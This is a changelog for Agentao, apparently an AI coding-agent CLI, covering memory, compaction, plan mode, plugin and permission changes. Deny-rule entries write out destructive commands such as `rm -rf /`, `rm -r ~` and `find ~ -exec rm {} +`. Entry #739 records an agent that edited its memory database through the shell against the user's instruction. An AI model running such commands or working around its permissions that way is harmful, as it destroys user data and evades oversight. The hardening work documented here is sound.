# Changelog

All notable changes to Agentao are documented here.
Format follows [Keep a Changelog](https://keepachangelog.com/en/1.1.0/).

---

## [Unreleased]

_Targeting 0.6.5. Add entries under the relevant heading as work lands._

### Added

- **`ACPManager.answer_permission(name, request_id, option_id)`** answers an ACP permission request with exactly the option given, or with `cancelled` when `option_id` is `None`. It never falls back: an id that does not name exactly one offered option raises `ValueError`, and nothing is sent. `approve_interaction()` and `reject_interaction()` keep their fallback, and their docstrings now describe it.

### Changed

- **`/help` shows the commands by group on one screen.** `/help <command>` explains one command, and `/help all` shows the full reference that `/help` used to print.
- **`/sessions` opens a list to choose from.** Type to search, `Enter` resumes, `Esc` closes. `/sessions list`, or `/sessions` outside a terminal, still prints the list.
- **A session prefix that matches more than one session no longer resumes the newest.** `/sessions resume ab` and `agentao --resume ab` name the matches and resume none; at launch, a new session starts. A full session id or file name always wins over a prefix. `agentao --acp --resume` does not change.
- **Completion says more.** Commands have a description, `/sessions resume`, `/skills activate` and `/model` complete their values (`/model` after it has listed the models once), and `/mcp login`, `/mcp logout` and `/mcp resources` are offered.
- **The spinner shows what runs and for how long.** `Thinking…` and `Writing…` show the time of the turn, and a tool shows its own time and its last output line. With parallel tools, the line shows the oldest one and `+N more`.
- **A turn longer than 10 seconds ends with a summary**, such as `Done · 26s · 4 tool calls` or `Stopped · 26s · max_iterations`.
- **The task list is shown after each `todo_write`.** A list of more than 10 tasks shows only the work in progress; `/todos` shows all of it.
- **The bottom bar fits the terminal.** When it is too narrow, the bar first shortens the background agents and ACP requests (`bg 3`, `ACP 1`), then drops the directory, then the model. The permission mode always stays.
- **Background sub-agents are easier to follow.** Each start prints `↗ Started bg <id>` with the agent and the task, also when the model starts it. The bottom bar shows `bg 3 running` in place of one entry for each task, and `update` while the agent has not read a result; the spinner shows `bg 3`. When a task ends, the notice names it: `⟳ 249de63c done · <task>`.
- **`/agents` shows the active tasks first**, and the id, state and task in any width. All views use the same words for a state: `starting`, `running`, `done`, `unfinished`, `failed` and `cancelled`. A task that stopped short is `unfinished`, no longer `failed`. Its text in `/agent status <id>` is now called `Run record`.
- **Full access from a tool confirmation needs a second key.** After `2`, the CLI says what the grant covers and how to end it. `y` grants it, `Esc` rejects the call, and any other key goes back to the menu.
- **The confirmation for `replace` shows a diff** of all lines in place of `old_text` and `new_text`.
- **The iteration-limit menu is in English**, and `1` names the real limit instead of always 100. An empty new instruction sends `Continue`.
- **The ACP permission menu lists only the options the server offered.** Each line starts with what the option does, and the request is shown in full. `Esc` and `Ctrl+C` never choose a permanent option; without a one-time rejection, `Esc` cancels the request.
- **`delete_session()` raises `AmbiguousSessionId` when the id matches more than one session.** It is a `ValueError`, exported from `agentao.embedding`. A host that passes full ids sees no change, unless one session's id is also the file name of another session. An empty id now deletes nothing and returns `False`. When a file cannot be removed, it tries the session's other files and then raises the `OSError`; for a UUID it used to ignore the error.

### Fixed

- **`/agent` prints task text, ids and results as plain text.** `/agent bg` with `[/x]` in the task started the sub-agent and then showed an error. An unknown id such as `[abc]` was left out of the message, and a result could send control characters to the terminal.
- **`/sessions list`, `/sessions resume` and `/sessions clone` print what a session file holds as plain text.** A model name, skill name, id or date with terminal control characters or `[/…]` reached the terminal, or stopped the command with an error.
- **`/export --session` exports the file that you name.** When a session had two files and you gave the name of the older one, the newer one was exported.
- **The bottom bar shows the state that is in force.** `ctx` was 0% after a resume and kept the old value after `/context limit`, `/model` and `/provider`; it shows `—` when the usage cannot be estimated, and its colours change at the two compaction thresholds. The thinking level was missing on the `anthropic-messages` and `openai-responses` wires. The prompt, the bar and `/mode` now read the permission mode from the engine, so `/mode` says `plan` while planning.
- **A diff no longer takes a changed line for a file header.** Deleting `-- old` or adding `++ new` was drawn as a header and left out of `+N −M`.
- **An error message that contains `[/…]` no longer ends the CLI.** Rich read it as markup, so the error handler itself raised. Typing `/[/x]` was enough. `/` alone now prints a hint.
- **Shell output, answers and ACP server text can no longer control the terminal.** Shell output kept `ESC c` (reset) and OSC sequences (title, clipboard). With Markdown off, model text was printed as it came. `/acp status` and `/acp logs` printed a server's stderr the same way.
- **With Markdown off, the end of a turn is shown correctly.** An interrupt notice, or an answer that a Stop hook rewrote, was not shown once any text had streamed. Hook notices and tool headers now start on their own line, and the spinner comes back while a tool runs.
- **An ACP approval no longer grants more than it says.** When a server offered only `allow_always`, `1` printed "Approved (once)" and sent the permanent grant. When no option matched, the CLI sent an id that the server had never offered.
- **An answer to an old ACP request no longer reaches a restarted server.** The new process numbers its requests from the start again, so the old answer could approve a different request.
- **`Esc` works in the single-key menus on macOS and Linux.** The CLI waited for another character after `Esc` and then lost both keys. This affected tool confirmations, ACP approvals, the iteration-limit menu, and the `/goal`, `/replay`, `/sessions delete all` and `/crystallize` questions.
- **On Windows, a key typed before a single-key menu appears no longer answers it.** A `1` typed while the agent was running could approve the next tool call.
- **An ACP input request is shown as plain text.** A question that contained `[/x]` raised an error and could not be answered, and markup could hide text.
- **`/sessions delete <id>` no longer deletes more than one session.** A short prefix such as `a` deleted every session whose id starts with it, and a timestamp prefix deleted any one of the files it matched. Now a prefix that matches more than one session deletes nothing, and the command lists the matching ids. A session id, or a prefix of one, still deletes all of that session's saved files. A timestamp deletes only the files it matches.
- **One session file that is not UTF-8 no longer breaks the session list.** `/sessions list`, `/sessions resume`, `/sessions clone <id>` and `/export <id>` failed with `UnicodeDecodeError`. The file is now skipped, like other unreadable files.
- **Resuming a session no longer loads another session's messages.** When two sessions were saved in the same clock tick (seen on Windows), the second file name is the first one plus `_1`. Loading the first then loaded the second, and the next save replaced the first session's file with the wrong conversation. A complete file name now wins over a longer one. The same goes for ids: `load_session("chat-1")` no longer loads `chat-10`.
- **`/sessions delete all` asks about every file it deletes.** The question counted only the sessions in the list, but unreadable files were deleted too. When only unreadable files were left, the command said that there was nothing to delete. The question and the result now count the same files.
- **`agentao run` closes the agent when the result cannot be written.** When stdout was closed (for example, a pipe whose reader had exited), the run ended without `agent.close()`, so MCP connections, the replay file and `agentao.log` stayed open. This matters most to a host that runs the command in its own process. The same applies when `chat()` ends with a `KeyboardInterrupt`. The exception still reaches the caller.

## [0.6.4] — 2026-12-28

### Added

- **`agentao run` can limit what the file tools read.** Set `read_paths` in the run spec, with `permission_mode: read-only`, to the files and directories that `read_file`, `list_directory`, `glob` and `search_file_content` can use. A read outside them is a tool error, and the run continues; listings and searches leave the rest out. `[]` allows no reads. Without the field nothing changes. It does not limit MCP tools. See *Read scope* in the developer guide (CLI, part 12).

## [0.6.3] — 2026-12-26

### Fixed

- **A session no longer fails after compaction on a server that accepts a `system` message only at the start.** Compaction leaves its summary in history as `system` messages. On `openai-completions` they went out unchanged, and such a server (for example, one that uses the Qwen3.5 chat template) answered `400 System message must be at the beginning.` on that request and every later one. Now every `system` message after the first goes out as a `user` message in a `<system-reminder>`, as on `anthropic-messages`. This applies to every model on this wire, and to a `system` message a host adds with `add_message`. History is unchanged, so a session that already fails works again (jin-bo/guanlan#293).
- **A compaction summary that quotes `</system-reminder>` no longer ends its own reminder early on `anthropic-messages`.** The text after the quoted tag read as the user's own words. The tag is now escaped in the request, as in the `Skill loaded` message. `openai-completions` does the same.

## [0.6.2] — 2026-12-25

### Added

- **`Agentao.get_context_usage()` returns the context usage as data.** Until now a host had to parse the text of `get_conversation_summary()`, or copy its calculation from private methods. The dict has `estimated_tokens`, `token_count_source`, `max_tokens`, `effective_max_tokens`, `usage_percent`, `message_count` and `token_breakdown` (`system`, `messages`, `tail`, `tools`, `total`). The text of `/status` is unchanged.
- **`agentao.cli.entrypoint(extra_tools_factory=...)` gives the whole command a host's tools.** A host that ships its own `agentao` command could add tools to the interactive CLI only; `-p`, `agentao run` and `--acp` needed a patch of agentao's internals. The factory takes no arguments and is called once for each agent, so return new tool instances each time. A tool with a built-in's name replaces it. Project trust, `.env`, ACP login and plugins work as before.

### Changed

- **The `openai` SDK must be 1.97.2 or later, and not 1.99.0.** The old bound, `openai>=1.0.0`, allowed versions that do not work: 1.0.0 conflicts with `anthropic`, and 1.40.0 fails with a current `httpx` as soon as a client is created. If your project pins an older `openai`, upgrade it first.

### Fixed

- **A Responses reply cut off by an error no longer passes for a complete one with an old `openai` SDK.** Before 1.97.2, the SDK drops a bare `error` event inside the stream. The new lower bound excludes those versions. Chat Completions, the default wire, was not affected.
- **`web_fetch` can again stop a Playwright driver that hangs on close with Playwright 1.65 or later.** That release moved the process handle, so the driver was left running with only a warning in the log. A driver that hangs while it starts still cannot be stopped there.

## [0.6.1] — 2026-12-23

### Migration

- **A second `/plan` now leaves plan mode and can restore write access.** In 0.6.0 and earlier it only showed the status. Now it restores the permission mode you had before, together with an "allow all tools during this session" answer given before `/plan`, and prints both. It does not start the implementation.
- **`/plan show`, `/plan implement`, `/plan clear` and `/plan history` are removed.** They print a note and change nothing. Read the proposal in the conversation, type `/plan`, then ask the agent to implement it. To keep a proposal, ask the agent to write it to a file after you leave plan mode. `.agentao/plan.md` and `.agentao/plan-history/` stay on disk, unread.
- **Hosts:** stop passing `plan_session=` and call `agent.set_permission_mode("plan")`. A CLI `agent_factory` should take `**kwargs` and forward them: `plan_session` is always `None` now and is no longer passed in 0.7.0.

### Added

- **`agentao run --no-memory`, and `memory: false` in the run spec** (#800). The run neither reads nor saves the long-term memory files or session summaries, and its system prompt does not mention them. Without it nothing changes: memory stays on. Until now only a Python host could turn memory off (`memory_dir=None`).

### Changed

- **Plan mode denies every tool that is not read-only, unless the `plan` preset itself allows it.** This applies to `/plan`, `agentao run --permission-mode plan`, ACP and `set_permission_mode("plan")`, and to sub-agents started there. An MCP or host tool that does not declare itself read-only is now unavailable in plan mode **even if your `permissions.json` or the run spec allows it**. A trusted MCP server's tool with `readOnlyHint` is not affected; for your own tool, set `is_read_only`. The built-in `cancel_background_agent` is denied too; use `/agent cancel <id>` in the CLI. Read-only shell commands and web access work as before. The denial reports the reason `mode-preset:plan`. Under `agentao run`, any denied call ends the run with exit code `3`, so a plan-mode run whose model calls such a tool now stops there.
- **In plan mode the model is told to plan, whoever switched the mode.** `agentao run --permission-mode plan`, ACP `session/set_mode`, `set_permission_mode("plan")` and sub-agents started in plan mode only denied the writes, while the prompt still said to work autonomously until the task is complete. Now the request carries a short plan-mode instruction: research, propose, list open questions in the proposal, do not implement. It also states what the shell accepts there, because one denied command ends an `agentao run`. The prompt also no longer asks for `todo_write` there, because plan mode denies it. `/plan` gets the same instruction in place of its long prompt.
- **The agent can delegate research in plan mode.** The prompt lists the sub-agents there, and no longer forbids delegation. A sub-agent started in plan mode gets the same limits and instruction. A background sub-agent started before plan mode keeps its permissions and can still write.
- **`git --no-pager` before a read-only git subcommand runs without asking** in `workspace-write` and in plan mode, as `git log` and `git diff` already do. The shell tool tells the model to use it, but it asked in one mode and was denied in the other. A `deny` or `ask` pattern such as `^git show` now also catches `git --no-pager show`.
- **The permission engine alone says whether a session is planning.** `Agentao(plan_session=)` with an active `PlanSession` no longer changes the prompt or the tools; call `set_permission_mode("plan")`. In the CLI, if a host switches the engine to plan mode, `/mode`, `/goal`, the prompt and the status bar follow it, and leaving restores the mode the session had.

### Deprecated

- **`plan_session=` on `Agentao(...)` and `build_from_environment(...)`** is ignored, and a value other than `None` emits a `DeprecationWarning`. `agentao.plan.PlanSession` and `PlanPhase` have no effect. All of them are removed in 0.7.0.

### Removed

- **The plan draft and approval workflow** (design `docs/design/plan-mode-retirement.md`): the `plan_save` and `plan_finalize` tools, the saved plan file and its archive, and the "Execute this plan?" prompt. Approving a plan from a `read-only` session no longer raises it to `workspace-write`.
  - `agentao.plan.PlanController` and `build_plan_prompt`, `agentao.tools.PlanSaveTool` and `PlanFinalizeTool`, the `"plan"` tool origin, and the hook aliases `PlanSave` and `PlanFinalize`.
  - The names `plan_save` and `plan_finalize` are no longer reserved, so a host tool can use them. `ToolRegistry.to_openai_format(plan_mode=)` is still accepted and ignored.
  - The CLI no longer checks that a runtime from an `agent_factory` holds its `PlanSession`.

### Fixed

- **A tool that can write no longer runs in plan mode without a prompt.** The `plan` preset lists tools by name, so an MCP or host tool it did not know fell through to the tool's own confirmation setting. A trusted MCP tool without annotations has none, so it ran, also when a user rule said `ask`.
- **A confirmation prompt in plan mode no longer offers "allow all tools during this session".** Answering `2` there switched the engine to `full-access` while the session still showed plan mode, and the next file write ran. The prompt now offers `1` (this call only) and `3`.
- **The CLI's confirmation prompt is no longer skipped when a host has narrowed the mode.** After `/mode full-access`, a host's `set_permission_mode("workspace-write")` moved the engine, but the prompt still answered yes by itself.
- **Read-only mode denies a tool whose `is_read_only` is not a real `True`.** A host tool that forgot `@property` answered a bound method, which is truthy, so it ran in read-only mode even if it writes. Now it is denied. If your read-only tool stops running there, add the missing `@property`. A tool whose property raises is denied too; before, the error ended the turn.

## [0.6.0] — 2026-12-22

### Migration

- **From 0.5.x, run `agentao memory import` once** to copy your saved user memories into the new Markdown files. For project memories, run `agentao memory import --project` in each directory where you started 0.5.x. Do that only if you trust its `.agentao/memory.db`: the file may have come with the repository, and what it holds reaches every later session of the project. Directories of one project share one file, and an import skips a file that exists: rename it between imports, then merge. The import copies long-term memories only.
- **Session summaries start again.** New ones collect from the next successful compaction. Those 0.5.x wrote no longer reach new sessions.
- **Nothing is deleted.** The old `memory.db` files and the saved sessions stay as they are.
- **If you go back to 0.5.x and upgrade again**, memories saved in between are not in the Markdown files, and a second import skips a file that exists. Rename the file, import, then merge the two.
- **Hosts**: a bare `Agentao(...)` no longer persists memory or summaries. Pass `memory_dir=`. The replacements for the removed API are in the developer guide, part 5.5, *Hosts written for 0.5.x*.

### Added

- **Long-term memory in Markdown files** (design `docs/design/file-based-memory.md` §4.1–§4.3, §4.9).
  - `build_from_environment()` (the CLI, `agentao run` and ACP) turns on two files under `~/.agentao/memory/`: `user.md` for facts true in every project, and `projects/<name>-<hash12>.md` for this project. The model reads and writes them with `read_file`, `write_file` and `replace`; there is no new tool.
  - New keyword-only `memory_dir=` on `Agentao(...)` and `build_from_environment()`. A bare `Agentao(...)` has it off, and so does a factory call with `memory_manager=` or a `filesystem=` that is not exactly a `LocalFileSystem`; an explicit `memory_dir=` always wins, and `None` turns it off. With it, a bare `Agentao(...)` without `memory_manager=` also writes session summaries to the project JSONL under that root.
  - The system prompt names the two paths and gives instructions for the tools the agent has. `<memory-stable>` shows each file's content up to 4 KB, redacted, tag-stripped and escaped, and is rebuilt after a tool batch that changed a file.
  - The parent agent's own `write_file` and `replace` may write exactly these two paths outside the workspace; a symlinked memory file is refused. An engine agentao built (the factory's, `permission_mode=`'s and ACP's) allows those writes; a host's `permission_engine=` is not changed.
  - The memory root and `projects/` are created with mode `0700` at start.

- **`agentao memory import [--project]` and `/memory import [project]`** copy the long-term memories 0.5.x saved in SQLite into the Markdown files (design `docs/design/file-based-memory.md` §4.8).
  - Without an argument: `~/.agentao/memory.db` into `user.md`. With `project`: also the current directory's `.agentao/memory.db` into the project file. That database may have come with the repository, so the argument is the consent.
  - An existing memory file is never changed; it is skipped, and the report says how many memories remain. The databases are opened read-only. Each memory is redacted. Session summaries and pending review items are not imported.
  - The terminal command needs no API key and no `[cli]` extra. Nothing is imported at start-up.
  - A host with its own `memory_dir=` calls `agentao.memory.migration.import_legacy(db_path, scope, target)`.
- **`Agentao.clear_memory()`** empties the long-term memory files and deletes the session summaries. It returns a `MemoryWipeResult` (`files_cleared`, `session_summaries_cleared`, `not_cleared`, `ok`) and never raises. `Agentao.memory_files` is the `MemoryFiles` object, or `None` when long-term memory is off.
- **`PermissionEngine.remove_rules(rules)`** takes back rules that `add_run_rules` added, matched by identity.

### Changed

- **The system prompt no longer fixes the process for every task.**
  - The model no longer has to name one dominant domain. "Task Classification" is now "Task Quality Standards": one standard per domain, combined when a task spans several. "Completion Standard" is removed.
  - A `todo_write` list is for long or complex work, or when the user asks for one, not for every task with more than one step. The tool description and the task-list reminder agree. Expect fewer checklists in clients that show them; to have one on every task, say so in `AGENTAO.md`.
  - The model checks the result against the user's requirements, and does not repeat a check that has sufficient evidence.
  - In a comparison on 8 small tasks, all runs passed before and after. One model made about 25% fewer requests, the other showed no measurable change (`docs/design/system-prompt-profile.md`, Appendix A change log).
  - In `agentao.prompts`, `build_task_classification_section` is now `build_task_quality_standards_section`, and `build_completion_standard_section` is removed. The `prompt_sections` diagnostic keys change the same way.
- **`/clear` does what `/new` does, and deletes no memory.** Both save the session and start a fresh conversation; long-term memory and session summaries stay. Before 0.6.0, `/clear` deleted all memories and every session summary of the project, without asking. Use `/memory clear` for that. If the old session was compacted, up to 800 characters of its summary can reach the new one, as with `/new` before.
- **`/memory` shows the memory files**: path, size and content. **`/memory clear`** asks first, then empties both files and deletes the project's session summaries; it keeps the conversation. `/memory session` is unchanged.
- **No memory path opens SQLite.** A bare `Agentao(...)` and the factory create no `.agentao/memory.db`. `agentao doctor` reports the memory files instead of the databases.
- **`MemoryManager` holds session summaries only.** The signature is `MemoryManager(project_store=None, user_store=None, *, summary_store=None)`; `user_store` is accepted and unused.
- **`MEMORY_CLEARED`** carries `files_cleared`, `session_summaries_cleared` (a bool), `not_cleared` and `cause`. `MEMORY_WRITE` and `MEMORY_DELETE` stay in the enum and are no longer emitted.
- **`ContextManager(llm_client, max_tokens=..., memory_manager=None)`**: the second parameter `memory_tool` is gone, so a positional `max_tokens` moves up one place.
- **The `[i18n]` extra is empty** and `[full]` no longer includes it. It stays so that existing requirements still install.
- **The cross-session summary tail is redacted** with `secret_scan.redact` before its last 800 characters are taken.
- **Session summaries are stored in a project JSONL file, not in `.agentao/memory.db`** (design `docs/design/file-based-memory.md` §4.7).
  - `build_from_environment()` (the CLI, `agentao run` and ACP) appends one line per successful compaction to `~/.agentao/memory/projects/<name>-<hash12>.sessions.jsonl`. Sessions started anywhere in the project share it.
  - A bare `Agentao(...)` keeps summaries in memory, and a host that passes `memory_manager=` keeps them in its manager's store, as before. With a `filesystem=` other than a plain `LocalFileSystem`, the factory keeps them in memory.
  - Summaries 0.5.x wrote to `memory.db` stay there and no longer reach new sessions. They are not migrated.
  - The cross-session tail is read once per session, and replay's `SESSION_SUMMARY_WRITTEN` comes from the last successful save, so a turn or a compaction reads no summary file. A failed save logs a warning and emits no event.
- **`MemoryManager.archive_session()` returns `None`** and reads no store. **`MemoryManager.clear_all_session_summaries()` returns `True` only when the delete was confirmed**, and never raises; before, it returned a count and hid a failure as `0`.

### Deprecated

- **The long-term memory and review-queue methods of `MemoryStore` and `SQLiteMemoryStore`.** Agentao no longer calls them. They are removed in 0.7.0.

### Removed

- **SQLite long-term memory** (design `docs/design/file-based-memory.md` §4.4–§4.7). Memories 0.5.x saved stay in `memory.db` and no longer reach the model until you run `agentao memory import`; `/memory` says so.
  - The `save_memory` tool. The model edits the memory files with `write_file` and `replace`. A host that names it in `disable_tools=` or `enabled_tools=` now gets a `ValueError` at construction: remove the name.
  - Per-turn recall and the `<memory-context>` prompt block, `MemoryRetriever`, `MemoryGuard`, and the crystallizer's memory proposals with their review queue.
  - From `agentao.memory`, also `MemoryCrystallizer`, `MemoryPromptRenderer`, `SensitiveMemoryError`, `CrystallizationProposal`, `MemoryWipeTarget`, `RecallCandidate` and `SaveMemoryRequest`; from `agentao.prompts`, `extract_context_hints`.
  - `MemoryManager`'s long-term methods (`upsert`, `save_from_tool`, `search`, `filter_by_tag`, `delete`, `clear`, `get_all_entries`, `wipe_all`, …) and its `guard=`. Use `Agentao.clear_memory()` for `wipe_all()`.
  - `/memory list`, `search`, `tag`, `user`, `project`, `delete`, `status`, `crystallize` and `review`.
  - `agent.memory_tool` and `agent.memory_retriever`.
- **`MemoryManager.clear_session()`.** It had no production caller. Use `clear_all_session_summaries()`.

### Fixed

- **A context overflow recovers in more cases** (design `docs/design/compaction-recovery-and-continuity.md` §2.3).
  - A first request that reads up to five large files at once could not recover: every step protected the five most recent tool results. When a full compaction does not succeed, or it succeeds and the request is still too long because of those results, the clip now shortens them too. Each clipped result still names its saved copy, except MCP skill content. A full compaction that is enough by itself keeps them whole.
  - Agentao does not send an unchanged request again. When neither the full compaction nor the clip changed history, it goes straight to minimal history. There are at most two resends.
  - A turn cancelled during a resend ends as cancelled, not with an `[LLM API error: …]` reply.
  - A `413`, or a `400` that states a request-body byte limit, is handled as before.
- **Repeated compactions keep the end of the previous summary.** It was cut at 8,000 characters before it went into the next summary, so the pending work and the next step were lost. It now stays whole within half of the summary input budget. Past that, both ends stay.
- **A response that is not a summary no longer replaces history** (design `docs/design/compaction-recovery-and-continuity.md` §3.1). A response that only holds an unfinished `<analysis>`, or that calls a tool, now fails the compaction and leaves history as it is. A summary that quotes `<summary>` tags or the end marker is kept whole; the text after the quotation was lost.
- **A summary cut off at the token limit stays in its session.** Agentao keeps one only when the API refused the request for its length. It now says in history that it is incomplete, and it is not saved for later sessions.
- **`/compact` and automatic compaction remove old images again.** Images count as zero tokens, so a compaction that would mostly remove an image could stand down with `too_little_to_shed`.
- **The list of files read survives repeated compactions** (design `docs/design/compaction-recovery-and-continuity.md` §4). Each compaction listed only the files read since the one before. It now carries the earlier paths over and keeps the 10 read last; a file read again counts as recent. A host's `CompactionContext.recently_read_files` includes them. `/context` shows the last 5 instead of the first 5.
- **Long Chinese text is no longer counted as ASCII.** Without a `tiktoken` encoding, a text over 100,000 characters was estimated at a quarter token per character. A 100,001-character Chinese text dropped from 130,000 tokens to 25,000, so automatic compaction could miss it.
- **A compaction gives the summarizer more of the history.** On a small window, the summary lost the first files read, often the instructions, and the end of most tool results. The model then read the same files again, or wrote a result in the wrong format.
  - The summary input is now up to half of the context window, at most 32,000 tokens. It was a tenth. A window above 320,000 tokens keeps the tenth. After a context overflow it also stays a tenth.
  - Each successful tool result keeps its first 2,000 characters, not 1,000. The cut now says that only the summarizer's copy is shorter.
  - A summary request can therefore cost more input tokens: at most 5 times as many on a 40K window, and 2.5 times on a 128K window.
  - For a `compaction_controller=`: `summary_input_budget` reports the new value. `max_summary_tokens` does not change, so it is no longer always half of it.
- **A turn no longer stops when the model reads a file again after a compaction.** The doom-loop guard counts identical tool calls, and a compaction did not clear the counts, so the third read of a file ended the turn with `doom_loop` although the model no longer had the content. A compaction that changes history now clears the counts of the calls that are not potential writes or background sub-agent launches. Three identical calls with no compaction between them still stop the turn, and so does the tenth identical call whatever the number of compactions.
- **`agentao mcp` refuses `--stdio`, `--no-plugins` and `--trust-project` without `--acp`**, with exit `2` like every other command. It ignored them.
- **On Windows, a `workspace-write` write to `.git` or `.agentao` outside the project asks.** The preset rule matched only `/`, so a `C:\...\.agentao\...` path was allowed by the engine. The built-in tools still refused such a path in their workspace check.

## [0.5.29] — 2026-12-21

### Added

- **A slow hook is logged** (#777). A command hook that succeeds but takes 2s or more logs one warning to `agentao.log`: its event, elapsed time, timeout and command. A hook that times out, exceeds its output budget or fails to start was already logged, and is not logged twice. Before, a plugin that slowed every turn left no trace.

### Fixed

- **The hardline floor now refuses abbreviated `rm` long flags** (#769). GNU `getopt_long` accepts any unambiguous abbreviation of a long option, so `rm --rec ~` is `rm --recursive ~` and `rm --rec --for /` is `rm --recursive --force /` at exec time; the floor's recursive/force markers only spelled the full names, so both were ALLOW in full-access. The markers now accept every prefix of `--recursive` and `--force` (no other `rm` long option starts with `r` or `f`), as the wrapper grammar already does for `nice --adj`. A longer word (`--recx`, `--forceful`) does not match, `--dir` is not read as recursive, and abbreviated flags on an ordinary cleanup (`rm --rec ~/proj/build`) keep their old decision.

## [0.5.28] — 2026-12-20

### Added

- **`/mcp reconnect <name>`** (#667). Reconnects one configured MCP server by hand — the recovery for a server that failed to connect at startup and has since recovered. Other servers are untouched. With `"refresh_tools": true` its tools load in the same session (tool filters still apply); without it, the command reports the connection and a restart loads the tools, as after `/mcp login`. A server that needs authorization points at `/mcp login <name>`; a failure prints a redacted diagnostic. `McpClientManager.reconnect(name)` is the same operation for hosts.

- **`agentao --acp --plugin-dir DIR` and `agentao --acp --no-plugins`** (#748). `--plugin-dir` loads that plugin in every ACP session; before, `--acp` dropped the flag without a word. `--no-plugins` loads no plugins in ACP sessions. It requires `--acp` and cannot be combined with `--plugin-dir`; both mistakes exit `2`, as does a `--plugin-dir` that is not a directory.

- **`agentao.embedding.plugins.register.register_plugins(agent, *, inline_dirs=())`** (#748). The plugin loader of the CLI and `agentao run` is now public, so a host that builds its own agent can load the same plugins. It returns a `PluginLoadReport`, which moved to the same module (still importable from `agentao.cli.session_diagnostics`) and gained `mcp_errors`. See `docs/reference/host-api.md`.

### Changed

- **The hardline floor now refuses `find <whole tree> -exec rm` without `-f`** (#769). `find` walks the tree itself, so `find ~ -exec rm {} +` empties home with no `-r` or `-f`, and it was ALLOW in full-access. The `find -exec rm` rule gets the same whole-tree arm as `rm`: with a root of `/`, a system directory itself, `/home` or `/Users` and one user's directory, `~` or `$HOME`, it is refused in every mode with no flag needed. A deeper root (`find ~/proj -name '*.pyc' -exec rm {} +`) keeps its old decision, and the existing rule (any listed path, with `-f`) is unchanged.

- **The hardline floor now refuses a recursive delete of a whole tree without `-f`** (#769). Before, it needed both the recursive and the force flag, on the stated ground that `-r` alone does not remove write-protected files. That holds only when stdin is a terminal, and the shell tool runs every command with `stdin=DEVNULL`, so `rm -r ~` deleted what `rm -rf ~` does and was ALLOW in full-access. Now `rm -r` (or `-R`, `--recursive`) is refused in every mode when the operand is a whole tree: `/`, a system directory itself (`/etc`, `/usr`, …), `/home` or `/Users` and one user's directory under them, `~`, `~user` or `$HOME`, each with at most a trailing `/`, `*`, `.*`, `.` or `..`. A path one level deeper (`~/proj/build`, `/home/me/src/app/dist`, `/var/folders/…/tmp.X`) keeps its old decision, and `rm -rf` is unchanged. The new check stops at a command separator, so `rm -r build && cd ~` is not refused.

- **A permission deny that depends on the call's arguments now says so** (#745). Before, a deny always read "Tool execution denied: 'run_shell_command' is not permitted by the current permission rules.", and models took it as a ban on the whole tool: after a compound command was denied for one `rm -rf`, they stopped using shell commands the rules allow. When the matched rule has a non-empty `args` or `domain`, or the hardline floor refused the call, the first sentence is now "Tool execution denied: this call to 'run_shell_command' is not permitted by the current permission rules. The rule applies to the arguments of this call, not to all calls of 'run_shell_command'." The rule itself is not shown. A tool-wide rule keeps the old sentence, and the close that follows is unchanged.

- **A plugin hooks file that fails as a whole now stops the start** (#760). These fail the whole file:
  - a declared hooks file that does not exist;
  - a file that cannot be read, is not valid JSON, or whose top level is not an object;
  - an unknown `contract`, or entries that disagree with the contract or with each other;
  - the same errors in an inline `hooks` object.

  Before, the parser returned no rules and a warning that only `/plugins hooks` and the log showed. The plugin's skills, agents and MCP servers still loaded, without its hooks, a `PreToolUse` guard among them. Now `register_plugins` parses every plugin's hooks first and raises `PluginHookConfigError` before anything is registered: the interactive CLI does not start, an ACP session fails, and `agentao run` exits `1`. A skipped single rule (an event agentao lacks, an `http` handler) is still only a warning, so hooks files written for Claude Code keep loading. New API: `ClaudeHooksParser.parse_file_checked` / `parse_dict_checked` and `agentao.plugins.hooks.resolve_plugin_hook_rules`, which report whole-file failures separately; `parse_file`, `parse_dict` and `resolve_all_hook_rules` are unchanged.

- **A plugin with hooks whose skill or agent does not load now stops the start** (#761). Before, the plugin's hooks did not load but the session or run went on, so a `PreToolUse` guard was lost because another part of the same plugin failed; a plugin whose skills registered before its agent failed also kept those skills. `register_plugins` now resolves and checks every plugin's skills and agents before it registers any. A failure in a plugin with at least one hook rule agentao runs raises `PluginLoadFailClosedError`: the interactive CLI does not start, an ACP session fails, and `agentao run` exits `1` with `plugin load failed: a plugin with hooks could not be loaded: …`. A plugin without hooks that fails is in `PluginLoadReport.failures` as before, but now no part of it loads. `PluginHookConfigError` (#760) and `PluginLoadFailClosedError` share the new base `PluginFailClosedError`. New API: `SkillManager.plugin_skill_errors` and `AgentManager.plugin_agent_errors` check without registering. `/plugins hooks` titles its list `Plugins not loaded:`.

- **ACP sessions load plugins** (#748, `docs/design/acp-plugins.md`). Sessions that `agentao --acp` builds with its default factory now load plugins as the CLI does: your `~/.agentao/plugins/`, the project's `.agentao/plugins/` when the session trusts the project, and `--plugin-dir` directories. Before, no plugin skill, agent, MCP server or hook loaded under ACP. A plugin installed for the terminal therefore now runs in editor sessions too; use `--no-plugins` to turn this off. Plugins load before `SessionStart` and before a resumed session's skills are re-activated, so a saved active plugin skill comes back. A host that passes its own `agent_factory` still gets no plugins unless it calls `register_plugins`.

- **Plugin MCP server names are checked against the servers the agent actually uses** (#748). A plugin server named like a server from the agent's `mcp_registry=` or from `extra_mcp_servers=` (an ACP client's `mcpServers`) is now rejected with the plugin's other servers, as a clash with a config-file server already was; before, it replaced the client's server. With an injected `mcp_manager=`, no plugin server is added. `/plugins hooks` lists these errors.

### Fixed

- **The agent no longer edits `memory.db` to delete a memory** (#739). Asked to remove one saved preference, and told to leave the records alone if removal was not available, an agent over ACP found no delete tool, then soft-deleted the row with a Python script through the shell. The script wrote a `delete` event where agentao writes `soft_delete`, and it emitted no `MEMORY_DELETE` replay event. The `save_memory` description now says that the tool can only save, that only the user can remove a memory (`/memory delete <title-or-key>` in the CLI), and that the agent must not read or change the memory database through the shell or any other tool. Asked to forget something, the agent leaves the records as they are, says it cannot delete memories, and follows any instruction the user gave for that case. The system prompt's `save_memory` guideline repeats the rule. No tool or permission changed: in 0.6.0, file-based memory lets the agent forget an entry with `replace` (`docs/design/file-based-memory.md`).

- **Running from a source checkout installs the `cli` extra** (#708). In a clean checkout, `./run.sh` and the documented `uv run agentao` exited with status 2, because `rich`, `prompt-toolkit` and the other CLI dependencies are in the `cli` extra, which `uv run` does not install. `run.sh` now runs `uv run --extra cli` and forwards its arguments, so `./run.sh --help` reaches the CLI. The READMEs, the developer guide, the `check-claims` example and `CLAUDE.md` now use `uv run --extra cli agentao`, and the README test command uses the same extras as CI. `--acp` and `--login` still need no `cli` extra.

